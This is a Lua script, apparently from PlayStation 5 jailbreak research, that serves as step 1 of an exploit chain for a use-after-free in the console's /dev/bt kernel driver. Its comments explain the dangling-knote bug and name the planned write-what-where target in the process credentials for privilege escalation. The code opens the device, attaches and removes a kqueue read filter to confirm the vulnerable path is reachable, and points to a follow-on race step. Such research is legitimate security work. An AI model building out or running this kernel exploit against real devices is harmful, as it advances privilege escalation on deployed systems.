-- Finding 15 — /dev/bt cdevpriv knlist UAF, STEP 1: non-destructive reachability.
-- (remote_lua_loader, PS5 Slim 14.00, game process pid 114.)
--
-- bt has a custom d_kqfilter (sub_80a60500) that, on EVFILT_READ, attaches the knote to the per-open
-- cdevpriv softc's knlist (softc+0x20) via knlist_add. The cdevpriv destructor (sub_80a60580) zeroes the
-- knlist words (sub_8051cab0) WITHOUT draining knotes, then free(softc) -> a knote left attached dangles.
-- Unlike dce F7 (per-PID refcounted softc the game pins), bt's softc is PER-OPEN -> we free it with our own
-- close. This is a game-process write-what-where candidate; target of the eventual write = ucred+0x60 bit 62.
--
-- THIS PROBE DOES NOTHING DANGEROUS: open bt, kqueue, EV_ADD(EVFILT_READ) on the bt fd, confirm it attaches
-- (ret 0), then EV_DELETE cleanly and close. NO free-while-attached, NO reclaim, NO fire. Pure reachability.
-- For an fd/cdev filter, kevent.ident = the bt fd; EVFILT_READ routes to the device d_kqfilter.
--
-- struct kevent (FreeBSD 11, 32B): ident@0 (u64), filter@8 (i16), flags@10 (u16), fflags@12, data@16, udata@24.
-- EV_ADD=1 EV_DELETE=2.  EVFILT_READ = -1 = 0xffff (bt d_kqfilter requires kn_filter==0xFFFF).
-- Run: python3 send_lua.py 192.168.48.93 9026 bt_uaf.lua

syscall.resolve({ getpid = 20, open = 5, close = 6, kqueue = 362, kevent = 363 })

local O_RDWR = 2
local EV_ADD, EV_DELETE = 1, 2
local EVFILT_READ = 0xffff   -- -1 as u16

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function cstr(s)
  local p = memory.alloc(#s + 1)
  for i = 1, #s do memory.write_byte(p + i - 1, s:byte(i)) end
  memory.write_byte(p + #s, 0); return p
end

-- kevent with ident=fd, given filter+flags
local function mk_kev(p, fd, flags)
  zero(p, 32)
  memory.write_dword(p + 0, fd)            -- ident low32 = bt fd
  memory.write_dword(p + 4, 0)             -- ident high32 = 0
  memory.write_word(p + 8, EVFILT_READ)    -- filter = -1
  memory.write_word(p + 10, flags)
end

function main()
  print("[BT1] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))

  local bt = num(syscall.open(cstr("/dev/bt"), O_RDWR, 0))
  print("[BT1] bt_fd=" .. bt .. " err=" .. errstr())
  if not (bt >= 0 and bt < 0x10000) then print("[BT1] /dev/bt open FAILED (gate sub_808119C0?) — stop"); return end

  local kq = num(syscall.kqueue())
  print("[BT1] kqueue=" .. kq .. " err=" .. errstr())
  if not (kq >= 0 and kq < 0x10000) then print("[BT1] kqueue FAILED — stop"); syscall.close(bt); return end

  local kev = memory.alloc(32)

  mk_kev(kev, bt, EV_ADD)
  local a = num(syscall.kevent(kq, kev, 1, 0, 0, 0))
  print("[BT1] EV_ADD(EVFILT_READ) ret=" .. a .. " err=" .. errstr() ..
        "  (0 => knote attached to bt softc+0x20 knlist => UAF path REACHABLE)")

  mk_kev(kev, bt, EV_DELETE)
  local d = num(syscall.kevent(kq, kev, 1, 0, 0, 0))
  print("[BT1] EV_DELETE          ret=" .. d .. " err=" .. errstr() .. "  (0 => knote removed cleanly)")

  syscall.close(kq)
  syscall.close(bt)
  print("[BT1] done — bt knote path " .. (a == 0 and "REACHABLE (proceed to step 2: free-while-attached race)" or "NOT reachable"))
end

main()
